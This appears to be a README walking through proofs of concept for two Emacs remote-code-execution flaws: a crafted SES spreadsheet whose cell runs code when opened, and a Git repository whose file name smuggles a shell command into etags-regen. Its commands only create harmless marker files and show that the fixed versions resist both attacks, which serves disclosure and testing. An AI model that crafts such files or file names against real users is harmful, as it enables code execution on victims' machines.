# CVE-2026-155801 and CVE-2026-155802 exploit walkthrough: step by step

Recorded on **Emacs 31.1** (vulnerable), on Linux, as a normal user named `victim`. Every step has the command, what to look for and a screenshot.

- [CVE-2026-155801: SES](#cve-2026-155801-ses)
- [CVE-2026-155802: etags-regen](#cve-2026-155802-etags-regen)
- [Both checks on the fixed version](#both-checks-on-the-fixed-version)

> [!WARNING]
> Run this only on your own system, preferably in a throwaway VM.

Start both from the top folder of this repository:

```bash
git clone https://github.com/banshpalharsh/emacs-ses-etags-rce-poc
cd emacs-ses-etags-rce-poc
```

---

## CVE-2026-155801: SES

**Attack in short:** the attacker sends or publishes a crafted spreadsheet file. The victim opens it in Emacs, and the code runs at once.

### Step 1: check the starting point

```bash
cd CVE-2026-155801-ses
emacs --version | head -n 1
grep ses-cell budget.ses
rm -f /tmp/ses_pwned.txt
ls /tmp/ses_pwned.txt
```

The crafted cell is named `mode-line-format`, and the marker file does not exist yet.

![Step 1](ses/step-1-before.png)

### Step 2: open the file and press nothing

```bash
emacs -Q -nw budget.ses
```

The mode line at the bottom shows `<<< mode-line :eval payload executed >>>`. The code has already run.

![Step 2](ses/step-2-file-opened.png)

### Step 3: read the marker file from a second terminal

```bash
cat /tmp/ses_pwned.txt
```

It contains `SES-PoC-payload-ran` and the output of `id` and `date`.

![Step 3](ses/step-3-result.png)

### Or run all steps at once

```bash
./check.sh
```

![check.sh on 31.1](ses/check-vulnerable.png)

### On a fixed version

Emacs rejects the file with an error, shows it as plain text and runs nothing.

![Fixed version](ses/fixed-version.png)

---

## CVE-2026-155802: etags-regen

**Attack in short:** the attacker publishes a Git repository in which one file name contains a shell command. The victim clones it, opens a source file and jumps to a definition, and the command runs.

### Step 1: build the attacker's repository and clone it as the victim

```bash
cd CVE-2026-155802-etags-regen
emacs --version | head -n 1
./make_repo.sh /tmp/etags-regen-poc
ls -l /tmp/etags-regen-poc/victim
head -n 1 /tmp/etags-regen-poc/victim/main.c
```

The payload is the name of the last file. `PWNED_etags_regen.txt` does not exist yet.

![Step 1](etags-regen/step-1-repository.png)

### Step 2: open the source file

```bash
emacs -Q -nw /tmp/etags-regen-poc/victim/main.c
```

Put the cursor on `helper` in line 3. `etags-regen-mode` is already on, although the user never enabled it. To confirm that, press `M-:` and enter:

```elisp
(message "etags-regen-mode is %s" etags-regen-mode)
```

![Step 2](etags-regen/step-2-file-opened.png)

### Step 3: press `M-.` (Alt and dot)

The shell splits the file name into separate commands, so Emacs shows `y.c: command not found`. The "not a valid tags table" message is a side effect.

![Step 3](etags-regen/step-3-after-M-dot.png)

### Step 4: read the result

```bash
ls /tmp/etags-regen-poc/victim
cat /tmp/etags-regen-poc/victim/PWNED_etags_regen.txt
```

The new file contains the output of `id`.

![Step 4](etags-regen/step-4-result.png)

### Or run all steps at once

```bash
./check.sh
```

![check.sh on 31.1](etags-regen/check-vulnerable.png)

### On a fixed version

`PWNED_etags_regen.txt` is not created, and the payload file is listed in `TAGS` like any other file.

---

## Both checks on the fixed version

Built from the `emacs-31` branch with both fixes. It reports itself as 31.2, ahead of the release.

![Both checks on the fixed build](fixed-version-check.png)
